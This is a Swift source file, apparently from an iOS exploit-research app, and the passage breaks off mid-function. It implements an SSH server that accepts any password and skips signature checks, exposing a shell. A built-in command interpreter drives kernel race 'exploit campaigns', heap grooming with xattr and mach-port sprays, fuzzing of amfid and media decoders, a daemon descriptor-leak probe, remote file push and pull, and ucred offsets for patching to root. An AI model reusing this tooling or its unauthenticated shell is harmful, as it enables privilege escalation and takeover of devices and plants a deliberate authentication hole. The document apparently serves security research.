// SSHServer.swift — the stage-C tail of SPBY Helper: an in-app SSH server
// that hands out a shell running with whatever uid the app process has.
//
// What is real here:
//   - A complete-enough SSH-2 server (RFC 4251/4253/4254/8731): version
//     exchange, KEXINIT negotiation including the RFC 4253 §7.1
//     guessed-first-packet discard modern clients rely on,
//     curve25519-sha256 key exchange, ssh-ed25519 host key,
//     chacha20-poly1305@openssh.com AEAD, userauth, session channels
//     with window accounting, and exec/shell requests.
//   - A real /bin/sh behind the session channel, wired over pipes with
//     posix_spawn (fork*()/PTYs are not available to an iOS app, so the
//     shell has no tty — there is a line-buffered command path, not an
//     interactive terminal).
//
// Honesty boundaries (keep in sync with the lab's evidence discipline):
//   - The shell runs with the app's CURRENT uid. Until stage C's kernel
//     write primitive patches the app's ucred (cr_uid/cr_ruid/cr_svuid
//     -> 0), that uid is the app's, NOT root — and the login banner
//     reports the real getuid() at connect time. Nothing here claims
//     root that stage C has not actually delivered.
//   - Any user/password is accepted and public-key signatures are NOT
//     verified: this is a debug shell for the phone's operator and it
//     says so in the banner. It is not a security boundary.

import Foundation
import Combine
import CoreGraphics
import CoreText
import QuickLook
import UIKit
import CryptoKit
import Darwin
import IOSurface
import Metal
import Network
import VideoToolbox
import CoreMedia

// MARK: - SSH constants (RFC 4253 / 4254 / RFC 8731)

private enum SSH {
    // generic transport messages
    static let disconnect = 1
    static let ignore = 2
    static let unimplemented = 3
    static let debugMsg = 4
    static let serviceRequest = 5
    static let serviceAccept = 6
    static let extInfo = 7

    // key exchange
    static let kexInit = 20
    static let newKeys = 21
    static let kexdhInit = 30
    static let kexdhReply = 31

    // userauth
    static let userauthRequest = 50
    static let userauthFailure = 51
    static let userauthSuccess = 52
    static let userauthBanner = 53

    // channel protocol (RFC 4254 §5.1)
    static let globalRequest = 80
    static let requestSuccess = 81
    static let requestFailure = 82
    static let channelOpen = 90
    static let channelOpenConfirmation = 91
    static let channelOpenFailure = 92
    static let channelWindowAdjust = 93
    static let channelData = 94
    static let channelExtendedData = 95
    static let channelEof = 96
    static let channelClose = 97
    static let channelRequest = 98
    static let channelSuccess = 99
    static let channelFailure = 100

    // our single-algorithm offer: we only speak one of everything, so
    // negotiation has exactly one outcome (see kexMatchesUs(_:)).
    static let kexAlgo = "curve25519-sha256"
    static let hostKeyAlgo = "ssh-ed25519"
    static let cipherAlgo = "chacha20-poly1305@openssh.com"
    static let macAlgo = "hmac-sha2-256"   // unused with an AEAD cipher
    static let version = "SSH-2.0-SPBY_1.0"

    static let maxPacketLength = 32768     // safety cap for parsed packets
}

// MARK: - Wire encoding helpers (RFC 4251)

/// Outgoing SSH packet builder.
private struct SSHPacket {
    private(set) var data = Data()

    mutating func u8(_ v: UInt8) { data.append(v) }
    mutating func u32(_ v: UInt32) {
        data.append(UInt8((v >> 24) & 0xFF))
        data.append(UInt8((v >> 16) & 0xFF))
        data.append(UInt8((v >> 8) & 0xFF))
        data.append(UInt8(v & 0xFF))
    }
    mutating func str(_ s: Data) {
        u32(UInt32(s.count))
        data.append(s)
    }
    mutating func str(_ s: String) { str(Data(s.utf8)) }
    mutating func raw(_ d: Data) { data.append(d) }

    /// SSH "mpint" (RFC 4251 §5): unsigned, leading zero bytes stripped, a
    /// single leading 0x00 prepended when the high bit would be set.
    mutating func mpint(_ raw: Data) {
        var d = Data(raw)
        while d.count > 1 && d.first == 0 { d.removeFirst() }
        if let f = d.first, f & 0x80 != 0 { d = Data([0]) + d }
        str(d)
    }
}

/// Incoming SSH message reader.
private struct SSHBuffer {
    private let data: [UInt8]
    private var idx = 0

    init(_ d: Data) { data = [UInt8](d) }

    var isEmpty: Bool { idx >= data.count }

    mutating func u8() throws -> UInt8 {
        guard idx + 1 <= data.count else { throw SSHError.badPacket }
        idx += 1
        return data[idx - 1]
    }
    mutating func u32() throws -> UInt32 {
        guard idx + 4 <= data.count else { throw SSHError.badPacket }
        var v: UInt32 = 0
        for i in 0..<4 { v = (v << 8) | UInt32(data[idx + i]) }
        idx += 4
        return v
    }
    mutating func string() throws -> Data {
        let n = try u32()
        guard idx + Int(n) <= data.count else { throw SSHError.badPacket }
        defer { idx += Int(n) }
        return Data(data[idx..<idx + Int(n)])
    }
    mutating func text() throws -> String {
        String(data: try string(), encoding: .utf8) ?? ""
    }
    mutating func boolean() throws -> Bool { try u8() != 0 }
    mutating func skip(_ n: Int) { idx += n }
}

private enum SSHError: Error {
    case badPacket
    case crypto(String)
    case spawn(String)
}

// MARK: - The /bin/sh behind a session channel (pipes + posix_spawn)

/// What a session channel talks to. ShellProcess is a real /bin/sh over
/// pipes; BuiltinShell is the in-process interpreter used when the iOS
/// sandbox denies posix_spawn (EPERM) — keep the surface identical.
private protocol ShellLike: AnyObject {
    var isAlive: Bool { get }
    var onData: ((Data) -> Void)? { get set }
    var onExit: ((Int32) -> Void)? { get set }
    func write(_ data: Data)
    func shutdownStdin()
    func terminate()
}

/// A /bin/sh wired over pipes. No PTY: forkpty()/fork() are not available
/// to an iOS app, so there is no job control and no tty — only
/// stdin/stdout/stderr (stderr merged into stdout) over pipes.
private final class ShellProcess: ShellLike {
    private(set) var pid: pid_t = -1
    private var stdinFD: Int32 = -1
    private var stdoutFD: Int32 = -1
    private let cond = NSCondition()
    private var pending = Data()
    private var stdinClosed = false

    /// Merged stdout+stderr chunks.
    var onData: ((Data) -> Void)?
    var onExit: ((Int32) -> Void)?

    var isAlive: Bool { stdoutFD >= 0 }

    func spawn(command: String?) throws {
        var stdinPipe: [Int32] = [0, 0]
        var stdoutPipe: [Int32] = [0, 0]
        guard pipe(&stdinPipe) == 0, pipe(&stdoutPipe) == 0 else {
            throw SSHError.spawn("pipe failed (errno \(errno))")
        }

        var fileActions: posix_spawn_file_actions_t?
        posix_spawn_file_actions_init(&fileActions)
        posix_spawn_file_actions_adddup2(&fileActions, stdinPipe[0], 0)
        posix_spawn_file_actions_adddup2(&fileActions, stdoutPipe[1], 1)
        posix_spawn_file_actions_adddup2(&fileActions, stdoutPipe[1], 2)

        var argv = ["/bin/sh"]
        if let cmd = command, !cmd.isEmpty { argv += ["-c", cmd] }

        var pidValue: pid_t = -1
        var spawned: Int32 = -1
        argv.withUnsafeBufferPointer { argBuf in
            var cStrings: [UnsafeMutablePointer<CChar>?] =
                argBuf.map { strdup($0) }
            cStrings.append(nil)
            defer { cStrings.forEach { if let p = $0 { free(p) } } }
            var envp: [UnsafeMutablePointer<CChar>?] = [nil]
            spawned = posix_spawn(&pidValue, "/bin/sh", &fileActions, nil,
                                  cStrings, envp)
            envp.removeAll()
        }
        posix_spawn_file_actions_destroy(&fileActions)

        // Child ends are consumed by the spawned sh.
        close(stdinPipe[0])
        close(stdoutPipe[1])
        stdinFD = stdinPipe[1]
        stdoutFD = stdoutPipe[0]

        if spawned != 0 {
            throw SSHError.spawn("posix_spawn failed: \(spawned)")
        }
        pid = pidValue

        // Feed stdin from a writer thread (never block the SSH queue).
        Thread { [weak self] in
            while let s = self {
                s.cond.lock()
                while s.pending.isEmpty && !s.stdinClosed { s.cond.wait() }
                if s.pending.isEmpty {
                    s.cond.unlock()
                    return
                }
                let chunk = s.pending
                s.pending.removeAll()
                s.cond.unlock()

                var off = 0
                while off < chunk.count {
                    let n = chunk.withUnsafeBytes { ptr in
                        Darwin.write(s.stdinFD, ptr.baseAddress! + off, chunk.count - off)
                    }
                    if n <= 0 { return }
                    off += n
                }
            }
        }.start()

        // One reader thread for merged stdout+stderr, then waitpid.
        Thread { [weak self] in
            guard let s = self else { return }
            var buf = [UInt8](repeating: 0, count: 65536)
            while true {
                let n = Darwin.read(s.stdoutFD, &buf, buf.count)
                if n <= 0 { break }
                s.onData?(Data(buf[0..<n]))
            }
            close(s.stdoutFD)
            s.stdoutFD = -1
            var status: Int32 = 0
            waitpid(s.pid, &status, 0)
            // Darwin wait macros are function-like C macros — decode manually:
            // exited iff (status & 0x7f) == 0, exit code then (status >> 8)
            // & 0xff; else signal was (status & 0x7f).
            let code: Int32 = (status & 0x7F) == 0
                ? (status >> 8) & 0xFF
                : 128 + (status & 0x7F)
            s.onExit?(code)
        }.start()
    }

    func write(_ data: Data) {
        cond.lock()
        pending.append(data)
        cond.unlock()
        cond.signal()
    }

    func shutdownStdin() {
        cond.lock()
        stdinClosed = true
        cond.unlock()
        cond.signal()
        if stdinFD >= 0 { close(stdinFD); stdinFD = -1 }
    }

    func terminate() {
        shutdownStdin()
        if pid > 0 { kill(pid, SIGTERM) }
    }
}

// MARK: - libproc bridge (not exposed to Swift; declare the C symbols)

/// libproc.h lives outside the Swift Darwin overlay, so bridge the two
/// calls BuiltinShell needs. Symbols resolve from libsystem at link time.
@_silgen_name("proc_listallpids")
private func c_proc_listallpids(_ buffer: UnsafeMutablePointer<pid_t>?,
                                _ size: Int32) -> Int32

@_silgen_name("proc_pidinfo")
private func c_proc_pidinfo(_ pid: pid_t, _ flavor: Int32, _ arg: UInt64,
                            _ buffer: UnsafeMutableRawPointer,
                            _ size: Int32) -> Int32

private let PROC_PIDT_SHORTBSDINFO: Int32 = 13

/// Mirror of struct proc_bsdshortinfo (libproc.h): 8 × uint32 then
/// char pbsd_comm[MAXCOMLEN==16]. PROC_PIDSHORTBSDINFO_SIZE == 48.
private struct proc_bsdshortinfo {
    var pbsd_pid: UInt32 = 0
    var pbsd_ppid: UInt32 = 0
    var pbsd_pgid: UInt32 = 0
    var pbsd_ruid: UInt32 = 0
    var pbsd_rgid: UInt32 = 0
    var pbsd_svuid: UInt32 = 0
    var pbsd_svgid: UInt32 = 0
    var pbsd_rfu: UInt32 = 0
    var pbsd_comm: (CChar, CChar, CChar, CChar, CChar, CChar, CChar, CChar,
                    CChar, CChar, CChar, CChar, CChar, CChar, CChar, CChar)
        = (0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
}

/// The iOS container sandbox denies posix_spawn of platform binaries
/// (posix_spawn("/bin/sh") → EPERM), so until stage C restores exec this
/// interpreter services the session channel with Darwin APIs only — no
/// fork, no exec. Honest by construction: it can only read what the app's
/// sandbox can read, and `uid0` reports the real setuid(0) outcome.
///
/// Deliberately NOT private: the same interpreter backs the app's in-app
/// console (see `consoleOutput(_:)`). One command surface, two front ends —
/// the SSH channel and the Console tab — so a diagnostic cannot drift between
/// what the button runs and what the shell runs.
final class BuiltinShell: ShellLike {
    private(set) var isAlive = true
    var onData: ((Data) -> Void)?
    var onExit: ((Int32) -> Void)?
    var onHit:  ((Int) -> Void)?
    var onRoot: (() -> Void)?

    private let work = DispatchQueue(label: "spby.ssh.builtin")
    private var stdinBuffer = Data()
    private var stdinClosed = false
    private var exited = false
    private var cwd = FileManager.default.currentDirectoryPath

    private static let helpText = """
        built-in commands (no /bin/sh on iOS: sandbox EPERM):
          help              this text
          id | whoami       real uid/gid of the app process
          uid0              honest setuid(0) probe + what root requires
          uname [-a]        kernel identification
          pwd | cd DIR      working directory
          ls [-l] [DIR]     directory listing
          cat FILE...       print files (sandbox-readable only)
          ps                process list (sysctl KERN_PROC)
          probe [NAME]      IOKit service reachability probe (§3.1 recon)
          probe -types N... sweep IOServiceOpen types 0-7 per service
          probe -methods NAME [TYPE]
                            sweep the user client's external-method
                            selectors 0..<40 (empty-arg discovery)
          probe -mjpeg [TYPE]
                            exact-shape dispatch against AppleJPEGDriver's
                            10 decoded 2022-dispatch selectors (0..9)
          probe -dcpwire    test whether IOSurface backing pages survive
                            madvise(MADV_DONTNEED) (DCP stale-map path probe)
          probe -surfoext   test whether IOSurface with kIOSurfaceMemoryRegion
                            (external anon-mmap backing) keeps pages wired
          surfoext          same as 'probe -surfoext' (no flag parsing needed)
          race [IT] [RD] [metal|classic|purgeable|volatile|poolflush|pref|pressure|pressureios]
                            §4C/§6 exploit-core campaign on-device; the mode
                            picks the fire path + §4B stale-formation attempt
                            (default metal = GPU blit through AGX on our own
                            purgeable-released buffer)
          ioscall [SEL] [sync|async] [w0] [w1] [w2]
                            call IOSurfaceRootUserClient selector SEL (default 5)
                            with a 24-byte struct; sel 5 is the app-reachable arm
                            of the IOSurface 27.2 not-ready fix
          jpeg              test JPEG DMA selectors after stage C ent patch
                            (s8=0xe00002bc→ent-gate bit clear; s8=CannotLock/0→gate reached)
          jrace [IT] [RD] [unmap|dontneed|freereusable|pressure|dontneed-dst]
                            §4B/§4E JPEG campaign: real s1 DMA submissions off
                            AppleJPEGDriver with OUR frames; the §4B reclaim
                            happens under a mapping the driver already took
          bgrace [ITERS]    §4B raw single-shot probe (s1-acquire → DONTNEED →
                            churn → re-fire); use `jrace` for full attribution
          madvprobe         §4B reclaim-primitive matrix: which madvise primitive
                            actually returns a frame while the VA stays valid
          gcprobe [HOLD_MB] [SPRAY]
                            §4B decisive test: is a Metal bytesNoCopy page actually
                            FREED by munmap (free-list reachable) or WIRED (never
                            released)? munmaps a canary-filled buffer under a live
                            AGX mapping, drains HOLD_MB of fresh pages + SPRAY sparse
                            page-table zones, then re-fires the device read and
                            classifies what came back (canary=wired / pattern|zeros=
                            released / structured=§4D HIT)
          avcfuzz [CORPUS] [START] [COUNT] [BUDGET_S] [SETTLE_S]
                            out-of-process AVC decode campaign: runs a corpus of
                            one-field H.264 mutants (lab/avcfuzz.py) through
                            VideoToolbox, classifies decode status, and checks the
                            CrashReporter oracle through the vended descriptor. A
                            NEW .ips report while our image list is unchanged is
                            the hit; a bad status is NOT. Writes avcfuzz.log.
          tracetail [N]     last N lines of the crash-surviving race trace
          reuseprobe [FREE] [SCAN]
                            §4B recycling depth: release FREE canary frames, then
                            fault SCAN frames and report the first index the
                            canary comes back at (how deep our frames sit)
          vtjpeg            lead C: does an app JPEG reach the kernel
                            AppleJPEGDriver decode path through VideoToolbox?
                            builds a 16x16 JPEG format description, decodes it
                            via VTDecompressionSession, and diffs loaded images
                            to place the decode in-process or out-of-process.
                            The VT userland client is JPEGH1.videodecoder, whose
                            helper calls IOConnectCallStructMethod(sel 7 =
                            startDecoder2024, 3488 B struct) — kext/kernel code.
          sysctl NAME       read a sysctl value
          daemons [root|reach|KW]
                            inventory the launchd job table from the readable
                            plists: each job's UserName + program. `root` lists
                            uid-0 jobs; `reach` also bootstrap_look_up2's every
                            root job's MachServices from THIS sandbox (the
                            reachability half of the root-attack-surface audit)
          amfid [mode]      root code-signing parser probe: build a container
                            dylib with a mutated code-signature SuperBlob and
                            dlopen it, so the kernel hands the bytes to amfid
                            (uid 0, auto-triggered). modes: control|empty|count|
                            count2|badoff|badlen|slots|trunc|typecount|noident,
                            rich, reqdepth <N>, load <name>, raw <hex>,
                            fuzz <N> [seed]
          selftest          in-app console bridge health check (safe, read-only)
          dyld [FILTER...]  loaded-image inventory (default: metal/compil/gpu/agx/llvm)
                            answers 'does this work happen in MY process?' — the
                            check that invalidated the Metal compiler as a foothold
          decmpfs [sub]     CVE-2026-113910 chunked-zlib sweep: Step-0 xattr
                            gate, then the 8-configuration chunk sweep from
                            Documents/decmpfs_vectors (read-only, classified);
                            sub: log [N] tail the sweep journal, vectors list
                            what loadVectors() sees, repeat [N] [cfg...] run
                            configs N times, saving raw read-backs to
                            Documents/decmpfs_reads, groom [N] spray the
                            kernel heap (xattr + mach ports) before each
                            produce=0 read to test attacker influence,
                            groom-ports [N] free pointer-rich mach messages
                            (ipc_kmsg port descriptors) before each read
          appendfile N B64  append base64 to Documents/N (dirs auto-created);
                            the chunked half of a remote file push
          readfile N [OFF] [LEN]
                            print base64 of Documents/N (or absolute path)
                            starting at OFF for LEN bytes; binary-safe pull
          peekmem HEX [NQ] read NQ 8-byte words at HEX (own address space,
                            vm_read_overwrite; unreadable -> kr=code). Sees
                            the shared cache: landed writes are visible
          fdleak [PATH] [PROBE...]
                            CVE-2026-112706 path: ask
                            com.apple.coremedia.mediaplaybackd.bytestream.xpc to
                            open an absolute path with the DAEMON's credentials
                            and vend back the descriptor. Runs the control (our
                            own open(), must be EPERM) first, then the handshake,
                            then boundary probes.
          xpcsend SVC [K=V...]
                            send one XPC dictionary to mach service SVC and
                            classify the reply (invalid/timeout/dictionary/error).
                            The delivery half of the root-surface audit: a
                            resolvable name is not the same as an accepted send.
          env | echo ...    environment / echo
          exit              close the channel
        Root (uid 0) requires stage C's kernel-write ucred patch.
        """

    /// exec request: run one command, then exit. shell request: announce,
    /// then read commands line-by-line from stdin until EOF or "exit".
    func run(command: String?) {
        work.async { [weak self] in
            guard let self = self else { return }
            if let cmd = command, !cmd.isEmpty {
                self.execute(cmd)
                if self.isAlive { self.finish() }
            } else {
                self.emit("SPBY built-in shell (no /bin/sh: sandbox EPERM; type 'help')\n")
            }
        }
    }

    func write(_ data: Data) {
        work.async { [weak self] in
            guard let self = self, self.isAlive else { return }
            self.stdinBuffer.append(data)
            self.drainLines()
        }
    }

    func shutdownStdin() {
        work.async { [weak self] in
            guard let self = self else { return }
            self.stdinClosed = true
            if self.stdinBuffer.isEmpty { self.finish() }
        }
    }

    func terminate() {
        work.async { [weak self] in self?.finish() }
    }

    // MARK: internals — all state confined to `work`

    private func drainLines() {
        while let nl = stdinBuffer.firstIndex(of: 0x0A) {
            let lineData = stdinBuffer.subdata(in: stdinBuffer.startIndex..<nl)
            stdinBuffer.removeSubrange(stdinBuffer.startIndex...nl)
            guard let line = String(data: lineData, encoding: .utf8) else { continue }
            if line.trimmingCharacters(in: .whitespaces) == "exit" {
                finish()
                return
            }
            execute(line)
            guard isAlive else { return }
            emit("spby(no-tty)> ")
        }
        if stdinClosed && stdinBuffer.isEmpty { finish() }
    }

    private func finish() {
        guard !exited else { return }
        exited = true
        isAlive = false
        onExit?(0)
    }

    // MARK: In-app console bridge

    /// When set, `emit` accumulates into `captureBuffer` instead of writing to
    /// the SSH channel. This is what lets the UI reuse the whole command
    /// surface without a socket: the interpreter is unchanged, only the sink
    /// moves.
    private var capturing = false
    private var captureBuffer = ""

    /// Run one built-in command line and return everything it wrote.
    /// Serialised by the caller (`ShellBridge` runs it on its own queue), and
    /// safe to call with no SSH session present.
    ///
    /// RE-ENTRANT: state is saved and restored around the call, so a command
    /// that itself invokes the bridge (the `selftest` command does, to exercise
    /// this exact path) does not clobber the outer capture.
    func consoleOutput(_ line: String) -> String {
        let savedFlag = capturing
        let savedBuf = captureBuffer
        capturing = true
        captureBuffer = ""
        for cmd in line.split(separator: "\n") {
            execute(String(cmd))
        }
        let out = captureBuffer
        capturing = savedFlag
        captureBuffer = savedBuf
        return out
    }

    private func emit(_ text: String) {
        if capturing {
            captureBuffer += text
            return
        }
        onData?(Data(text.utf8))
    }

    private func execute(_ line: String) {
        let parts = tokenize(line)
        guard !parts.isEmpty else { return }
        let out: String
        switch parts[0] {
        case "help": out = Self.helpText + "\n"
        case "id": out = cmdID()
        case "whoami": out = pwName(getuid()) + "\n"
        case "uid0": out = cmdUID0()
        case "uname": out = cmdUname(args: Array(parts.dropFirst()))
        case "pwd": out = cwd + "\n"
        case "cd":
            let target = parts.count > 1 ? resolve(parts[1]) : pwDir()
            var isDir: ObjCBool = false
            if FileManager.default.fileExists(atPath: target, isDirectory: &isDir),
               isDir.boolValue {
                cwd = target
                out = ""
            } else {
                out = "cd: \(target): not a directory\n"
            }
        case "ls": out = cmdLS(args: Array(parts.dropFirst()))
        case "cat": cmdCat(args: Array(parts.dropFirst())); return
        case "ps": out = cmdPS()
        case "daemons": out = cmdDaemons(Array(parts.dropFirst()))
        case "ent": out = cmdEntitlements()
        case "probe": out = cmdProbe(args: Array(parts.dropFirst()))
        case "surfoext": out = cmdProbe(args: ["-surfoext"])
        case "race": out = cmdRace(args: Array(parts.dropFirst()))
        case "ave": out = cmdAVE(args: Array(parts.dropFirst()))
        case "jpeg": out = cmdJPEG(args: Array(parts.dropFirst()))
        case "ioscall": out = cmdIOSCall(args: Array(parts.dropFirst()))
        case "ioscensus": out = cmdIOSCensus(args: Array(parts.dropFirst()))
        case "iosclirace": out = cmdIOSCliRace(args: Array(parts.dropFirst()))
        case "iosrace": out = cmdIOSRace(args: Array(parts.dropFirst()))
        case "metalfuzz": out = cmdMetalFuzz(args: Array(parts.dropFirst()))
        case "metalblit": out = cmdMetalBlit(args: Array(parts.dropFirst()))
        case "agxfuzz": out = cmdAGXFuzz(args: Array(parts.dropFirst()))
        case "svclookup": out = cmdSvcLookup(args: Array(parts.dropFirst()))
        case "amfid":
            let rest = Array(parts.dropFirst())
            if rest.first == "fuzz" {
                out = AmfidProbe.fuzz(count: rest.count > 1 ? (Int(rest[1]) ?? 64) : 64,
                                      seed: rest.count > 2 ? (UInt64(rest[2], radix: 16) ?? 0) : 0)
                    .joined(separator: "\n") + "\n"
            } else {
                out = AmfidProbe.run(mode: rest.first ?? "control",
                                     arg: rest.count > 1 ? rest[1] : nil)
            }
        case "fontprobe": out = cmdFontProbe(args: Array(parts.dropFirst()))
        case "mtshader": out = cmdMTShader(args: Array(parts.dropFirst()))
        case "mtfuzz": out = cmdMTFuzz(args: Array(parts.dropFirst()))
        case "dyld": out = cmdDyld(args: Array(parts.dropFirst()))
        case "fdleak": out = cmdFdLeak(args: Array(parts.dropFirst()))
        case "xpcsend": out = cmdXPCSend(args: Array(parts.dropFirst()))
        case "decmpfs": out = cmdDecmpfs(args: Array(parts.dropFirst()))
        case "appendfile": out = cmdAppendFile(args: Array(parts.dropFirst()))
        case "cmop": out = cmdCMOp(args: Array(parts.dropFirst()))
        case "cmsweep": out = cmdCMSweep(args: Array(parts.dropFirst()))
        case "cmraw": out = cmdCMRaw(args: Array(parts.dropFirst()))
        case "cmkey": out = cmdCMKey(args: Array(parts.dropFirst()))
        case "writefile": out = cmdWriteFile(args: Array(parts.dropFirst()))
        case "readfile": out = cmdReadFile(args: Array(parts.dropFirst()))
        case "statfile": out = cmdStatFile(args: Array(parts.dropFirst()))
        case "peekmem": out = cmdPeekMem(args: Array(parts.dropFirst()))
        case "cgbias": out = cmdCGBias(args: Array(parts.dropFirst()))
        case "shading": out = cmdShading(args: Array(parts.dropFirst()))
        case "docdir": out = cmdDocDir(Array(parts.dropFirst()))
        case "pdfdraw": out = cmdPDFDraw(args: Array(parts.dropFirst()))
        case "pdfpreview": out = cmdPDFPreview(args: Array(parts.dropFirst()))
        case "qltest": out = cmdQLTest(args: Array(parts.dropFirst()))
        case "vtprobe":
            out = VTProbe.run(slices: parts.count > 1 ? (Int(parts[1]) ?? 1) : 1)
                .joined(separator: "\n") + "\n"
        case "vtprobe-ext":
            out = VTProbe.runAnnexB(relPath: parts.count > 1 ? parts[1] : "")
                .joined(separator: "\n") + "\n"
        case "vtjpeg":
            out = VTProbe.runJPEG().joined(separator: "\n") + "\n"
        case "avread":
            out = VTProbe.runAVRead(relPath: parts.count > 1 ? parts[1] : "",
                                    native: parts.count > 2 && parts[2] == "native")
                .joined(separator: "\n") + "\n"
        case "avplay":
            out = VTProbe.runAVPlay(relPath: parts.count > 1 ? parts[1] : "")
                .joined(separator: "\n") + "\n"
        case "avthumb":
            out = VTProbe.runAVThumb(relPath: parts.count > 1 ? parts[1] : "")
                .joined(separator: "\n") + "\n"
        case "fuzzsvc": out = cmdFuzzSvc(args: Array(parts.dropFirst()))
        case "jrace": out = cmdJRace(args: Array(parts.dropFirst()))
        case "bgrace": out = cmdBGRace(args: Array(parts.dropFirst()))
        case "madvprobe": out = cmdMadvProbe(args: Array(parts.dropFirst()))
        case "gcprobe": out = cmdGCProbe(args: Array(parts.dropFirst()))
        case "avcfuzz": out = cmdAVCFuzz(args: Array(parts.dropFirst()))
        case "tracetail": out = cmdTraceTail(args: Array(parts.dropFirst()))
        case "reuseprobe": out = cmdReuseProbe(args: Array(parts.dropFirst()))
        case "selftest": out = cmdSelfTest()
        case "sysctl": out = cmdSysctl(args: Array(parts.dropFirst()))
        case "env":
            out = ProcessInfo.processInfo.environment
                .map { "\($0.key)=\($0.value)" }.sorted().joined(separator: "\n") + "\n"
        case "echo": out = parts.dropFirst().joined(separator: " ") + "\n"
        case "quit": finish(); return
        default:
            out = "builtin: unknown command '\(parts[0])' (try 'help')\n"
        }
        if !out.isEmpty { emit(out) }
    }

    private func cmdID() -> String {
        let uid = getuid(), euid = geteuid(), gid = getgid()
        var s = "uid=\(uid)(\(pwName(uid))) euid=\(euid)(\(pwName(euid))) " +
                "gid=\(gid)(\(grName(gid)))\n"
        if uid != 0 {
            s += "(not root — stage C's kernel-write ucred patch has not landed)\n"
        }
        return s
    }

    /// The honest root probe: setuid(0) from a mobile process fails on
    /// iOS 27.x (the kernel denies it without the ucred patch). Reports
    /// the REAL outcome and what is missing — no fake success.
    private func cmdUID0() -> String {
        let before = getuid()
        let rc = setuid(0)
        if rc == 0 && getuid() == 0 {
            return "uid \(before) → 0 — the ucred patch is live\n"
        }
        let err = String(cString: strerror(errno))
        return """
            setuid(0) → rc=\(rc), errno=\(errno) (\(err)); getuid() still \(getuid())
            On iOS 27.x a mobile process cannot setuid(0) from userspace. Root here
            requires the stage-C kernel write primitive to patch this proc's ucred
            (proc →+0x18→ p_proc_ro →+0x28→ p_ucred; cr_uid +0x18 / cr_ruid +0x1c /
            cr_svuid +0x20 → 0 — offsets_27.0.1.json). The primitive is the open
            research milestone (§4E), not a flag we can flip from userspace.
            """
            .appending("\n")
    }

    /// peekmem HEXADDR [NQWORDS] — read NQWORDS 8-byte words at HEXADDR in
    /// this process's address space via vm_read_overwrite (a bad address
    /// returns a kern return code instead of crashing the app). The shared
    /// cache — including its dyld-dirtied rw- pages — is mapped in every
    /// process, so a landed out-of-process write is visible here.
    private func cmdPeekMem(args: [String]) -> String {
        guard let first = args.first else {
            return "usage: peekmem HEXADDR [NQWORDS (1..32, default 2)]\n"
        }
        let hex = first.lowercased().hasPrefix("0x") ? String(first.dropFirst(2)) : first
        guard let addr = UInt64(hex, radix: 16) else {
            return "peekmem: bad address: \(first)\n"
        }
        let n = args.count > 1 ? (UInt64(args[1]) ?? 2) : 2
        let words = min(max(n, 1), 32)
        var lines: [String] = []
        var cur = addr
        for _ in 0..<words {
            var buf = [UInt64](repeating: 0, count: 1)
            var outSize: vm_size_t = 0
            let kr = buf.withUnsafeMutableBytes { raw -> kern_return_t in
                vm_read_overwrite(mach_task_self_, vm_address_t(cur), 8,
                                  vm_address_t(UInt(bitPattern: raw.baseAddress)),
                                  &outSize)
            }
            if kr != KERN_SUCCESS {
                lines.append(String(format: "%012llx: UNREADABLE kr=%d\n", cur, kr))
                break
            }
            lines.append(String(format: "%012llx: %016llx\n", cur, buf[0]))
            cur += 8
        }
        return lines.joined()
    }

    /// cgbias — print THIS process's view of the shared-cache slide by
    /// dlsym'ing a known CoreGraphics symbol (unslid 0x183c43f34 on the
    /// 24A446 cache). If different processes report different biases on
    /// one boot, the cache slide is per-process and cross-process address
    /// math must use each side's own bias.
    private func cmdCGBias(args: [String]) -> String {
        let h = dlopen("/System/Library/Frameworks/CoreGraphics.framework/CoreGraphics", RTLD_LAZY)
        guard let h = h else {
            return "cgbias: dlopen CoreGraphics failed: " +
                   String(cString: dlerror()) + "\n"
        }
        guard let p = dlsym(h, "CGColorSpaceCreateDeviceGray") else {
            return "cgbias: dlsym failed: " + String(cString: dlerror()) + "\n"
        }
        let runtime = UInt64(UInt(bitPattern: p))
        let unslid: UInt64 = 0x183c43f34
        let slide = runtime - unslid
        return String(format: "cgsym runtime %#llx unslid %#llx -> slide %#llx (delta %#llx)\n",
                      runtime, unslid, slide, runtime - unslid)
    }

    /// shading — CVE-2026-112611 app-driven probe loop (see ShadingSelftest.swift).
    ///   shading [BASEHEX] [COUNT] [BASESLOT] [R] [PAD] [nosave]
    /// Defaults: BASESLOT=93 (in-process map), COUNT=3, R=95, PAD=100.
    private func cmdShading(args: [String]) -> String {
        func hex(_ s: String) -> UInt64? {
            UInt64(s.lowercased().hasPrefix("0x") ? String(s.dropFirst(2)) : s,
                   radix: 16)
        }
        if args.first == "sent" {
            let r = args.count > 1 ? (Int(args[1]) ?? 96) : 96
            let top = args.count > 2 ? (Int(args[2]) ?? 95) : 95
            return ShadingSelftest.runSentinel(r: r, topSlot: top)
        }
        if args.first == "rd" {
            // shading rd <ABSOLUTEHEX>            — read *(ABS) via the
            //                                        fault-address channel
            // shading rd rel <+/-OFFSETHEX>        — read *(fp+OFFSET); OFFSET
            //                                        is fp-relative, e.g. -0x2f8
            // Both self-calibrate the draw fp from an in-band trap, so no
            // stale absolute from a previous (different-thread) command.
            if args.count > 1, args[1] == "rel" {
                let raw = args.count > 2 ? args[2] : "0"
                let neg = raw.hasPrefix("-")
                let mag = hex(neg ? String(raw.dropFirst()) : raw) ?? 0
                let off = neg ? -Int64(bitPattern: mag) : Int64(bitPattern: mag)
                return ShadingSelftest.runReadSelf(target: UInt64(bitPattern: off),
                                                   relative: true)
            }
            guard args.count > 1, let t = hex(args[1]) else {
                return "usage: shading rd <ABSOLUTEHEX> | shading rd rel <+/-OFFSETHEX>\n"
            }
            return ShadingSelftest.runReadSelf(target: t, relative: false)
        }
        if args.first == "fm" {
            guard args.count > 1, let target = hex(args[1]) else {
                return "usage: shading fm TARGETHEX [COUNT] [FPOFFHEX]\n"
            }
            let count: UInt64 = args.count > 2 ? (UInt64(args[2]) ?? 3) : 3
            let off: UInt64 = args.count > 3 ? (hex(args[3]) ?? 0x840) : 0x840
            return ShadingSelftest.runFakeMesh(readTarget: target, count: count,
                                               fpOff: off)
        }
        if args.first == "fm3" || args.first == "fm4" || args.first == "fm5" {
            // fm3 M T [C]: fm map + fm2 marker extras, fm-verified records.
            // fm4 M T [C]: same but records value = slot(60) (fm2-style).
            // fm5 M T [S] [B]: same but out[60..62] = slot(36) (fm2 src-window
            //                  ptrs); optional snapshot dollar: S=1 stores the
            //                  post-draw frame scan (write-field diffing).
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0) : 0
